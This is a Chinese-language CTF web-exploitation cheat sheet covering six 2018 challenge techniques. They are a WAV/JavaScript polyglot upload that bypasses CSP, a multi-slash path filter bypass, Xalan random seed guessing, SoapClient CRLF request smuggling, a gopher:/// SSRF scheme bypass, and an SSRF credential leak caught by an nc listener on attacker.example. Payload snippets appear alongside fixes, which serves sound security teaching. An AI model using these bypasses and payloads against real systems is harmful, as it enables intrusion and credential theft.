# CTF Web - 高级服务端技术（第 3 部分）

CVE 时代与 2018 时代的高级服务端技术（CSAW、35C3、ASIS、PlaidCTF）。第 1-2 部分参见 [server-side-advanced.md](server-side-advanced.md) 和 [server-side-advanced-2.md](server-side-advanced-2.md)。

## 目录
- [通过 .wave 扩展名绕过 WAV 多语言文件上传（PlaidCTF 2018）](#wav-polyglot-upload-bypass-via-wave-extension-plaidctf-2018)
- [多斜杠 URL 解析器 `path.startswith` 绕过（CSAW 2018 Finals）](#multi-slash-url-parser-pathstartswith-bypass-csaw-2018-finals)
- [Xalan XSLT math:random() 种子猜测（35C3 2018）](#xalan-xslt-mathrandom-seed-guess-35c3-2018)
- [SoapClient _user_agent CRLF 方法走私（35C3 2018）](#soapclient-_user_agent-crlf-method-smuggling-35c3-2018)
- [`gopher://` 无主机 URL 协议绕过（35C3 2018）](#gopher-no-host-url-scheme-bypass-35c3-2018)
- [通过攻击者指定的出站 URL 泄露 SSRF 凭据（ASIS Finals 2018）](#ssrf-credential-leak-via-attacker-specified-outbound-url-asis-finals-2018)

---

---

## 通过 .wave 扩展名绕过 WAV 多语言文件上传（PlaidCTF 2018）

**模式（idIoT: Action）：** 站点接受 `ogg/wav/wave/webm/mp3` 上传，并通过解析 RIFF/WAVE 头进行校验。CSP 为 `script-src 'self'`，因此内联 XSS 无法执行，但指向已上传文件的同源 `<script src=...>` 可以运行。浏览器拒绝加载 Content-Type 以 `audio/` 开头的响应，但许多发行版上的 Apache 没有针对 `.wave` 扩展名的 MIME 映射，会以默认方式（通常是 `application/octet-stream` 或没有 `Content-Type`）提供该文件。

**利用构造：**
1. 构造一个文件，其开头字节可被解析为合法的 RIFF/WAVE 容器，但其 `data` chunk 的内容会打开一个 JavaScript 块注释并嵌入 payload。
2. 以 `.wave`（而非 `.wav`）扩展名保存，使 Apache 不会将其标记为音频。
3. 通过现有的 XSS sink 注入 `<script src="/uploads/evil.wave"></script>` —— 浏览器现在从同源 URL 执行脚本，满足 `script-src 'self'`。

```text
RIFF=1/*WAVEfmt ..........]................LIST....INFO
ISFT....Lavf57.83.100.data........................
........*/ ; alert(1);
```
十六进制视图（截断）：前 4 个字节 `52 49 46 46` 仍然构成 `RIFF`；古怪的长度字段 `3d 31 2f 2a`（`=1/*`）对 WAV 解析器是合法的，但同时会打开一个 JS 注释，一直延伸到 `*/ ;alert(1);` 尾部，即 `data` chunk 的末尾。

**关键洞察：** 只检查魔数或基于扩展名的 MIME 的文件上传过滤器，可被任何 Web 服务器没有显式映射的扩展名击败。对照服务器的 MIME 数据库（`mime.types`）测试每种被允许的扩展名——凡是落到 `application/octet-stream` 的那个，就会成为 `script-src 'self'` 下的脚本 gadget。修复方式：为用户上传强制设置严格的响应 `Content-Type`（例如 `application/octet-stream` + `Content-Disposition: attachment`）。

**参考：** PlaidCTF 2018 — writeup 10018

---

## 多斜杠 URL 解析器 `path.startswith` 绕过（CSAW 2018 Finals）

**模式：** 服务器代码拒绝解析后路径以 `/flaginfo` 开头的 URL，但大多数 HTTP 栈会将连续斜杠等价地解析。多加一个斜杠会把解析后的路径变为 `//flaginfo`，从而破坏 `startswith("/flaginfo")`，同时仍会路由到真实端点。

```text
# Filtered
http://127.0.0.1:5000/flaginfo
# Allowed
http://127.0.0.1:5000///flaginfo
```

**关键洞察：** 检查解析后 URL 的过滤器与最终路由请求的解析器之间存在差异。当过滤器是字符串比较而非结构化匹配时，始终测试 `///`、`/./`、`%2f` 和 `http:/127.0.0.1` 这些排列。

**参考：** CSAW 2018 Finals — NekoCat，writeup 12130、12144

---

## Xalan XSLT math:random() 种子猜测（35C3 2018）

**模式：** Xalan 的 `math:random()` 扩展使用 C 的 `srand(time(NULL))`。挑战泄露了 5 个连续的随机值；暴力枚举 3 个连续种子（`t-1`、`t`、`t+1`），使用 libc `rand()` 找到与泄露值匹配的那个，然后预测下一个值。

```c
for (long base = time(NULL) - 1; base <= time(NULL) + 1; base++) {
    srand(base);
    for (int j = 0; j < 5; j++) {
        long long v = llround((double)rand() / RAND_MAX * 4294967296.0);
        /* compare with leaked values */
    }
}
```

**关键洞察：** 任何暴露数学扩展的 XSLT 引擎通常都直接代理到 libc 的 rand/srand；种子是秒级粒度的时间值，只需 3 个值的暴力枚举即可破解。

**参考：** 35C3 CTF 2018 — Juggle，writeup 12803

---

## SoapClient _user_agent CRLF 方法走私（35C3 2018）

**模式：** PHP 的 `SoapClient` 允许用户代码设置 `_user_agent` 属性。该字符串未经 CRLF 过滤就被插入到 HTTP 请求中，因此注入 `\r\n\r\n` 后跟一个完整的 HTTP 请求，就能从同一条 TCP 连接走私出*第二个*请求——把仅支持 POST 的原语变成 GET（或任何其他方法），命中仅限 localhost 的管理端点。

```php
$c = new SoapClient(null, [
    'location'   => 'http://target/soap',
    'uri'        => 'x',
    'user_agent' => "x\r\nX-Forwarded-For: 127.0.0.1\r\n\r\nGET /admin HTTP/1.1\r\nHost: target\r\n\r\n"
]);
$c->__soapCall('x', []);
```

**关键洞察：** 任何允许你在反序列化对象中设置“魔术”HTTP 头字符串的序列化 gadget 都会变成 HTTP 走私器。`SoapClient->_user_agent` 和 `SoapClient->_cookies` 是这方面的典型 PHP gadget。

**参考：** 35C3 CTF 2018 — post，writeup 12808

---

## `gopher://` 无主机 URL 协议绕过（35C3 2018）

**模式：** 白名单校验器仅在 URL 有主机时才执行协议检查（`parsed.scheme in ('http','https') if parsed.host`）。`gopher:///host:port/data` 在某些解析器中会让主机为空，从而完全跳过检查，于是请求后端使用 gopher 与任意 TCP 服务（MSSQL、Redis、SMTP）通信。

```text
gopher:///127.0.0.1:1433/_<raw TDS bytes>
```

**关键洞察：** 始终对每种 URL 协议在有和没有 `//host` 两种情况下都对照校验器进行测试，因为解析器与校验器之间的不匹配是不对称的。`gopher:///x`、`file:///x` 和 `jar:file:///x` 是常见的协议绕过方式。

**参考：** 35C3 CTF 2018 — post，writeup 12808

---

## 通过攻击者指定的出站 URL 泄露 SSRF 凭据（ASIS Finals 2018）

**模式：** 服务器从用户可控的 URL 获取资源，并将自身的 HTTP Basic 凭据附加到请求中。将该 URL 指向攻击者控制的主机；收到的入站请求会带有 `Authorization: Basic <base64(user:pass)>`。

```http
# Listener (attacker side)
nc -lvnp 80

# Victim sends:
GET / HTTP/1.1
Host: attacker.example
Authorization: Basic YmlnYnJvdGhlcjo0UWozcmM0WmhOUUt2N1J6
```

**关键洞察：** 只要客户端库使用按请求凭据（`requests.auth`、`urllib3 auth_header`、Python `http.client` 默认凭据），且攻击者能选择目标 URL，任何 SSRF 都会泄露这些凭据。在重定向时剥离 `Authorization`，永远不要默认附加凭据。

**参考：** ASIS CTF Finals 2018 — Gunshop 2，writeup 12420
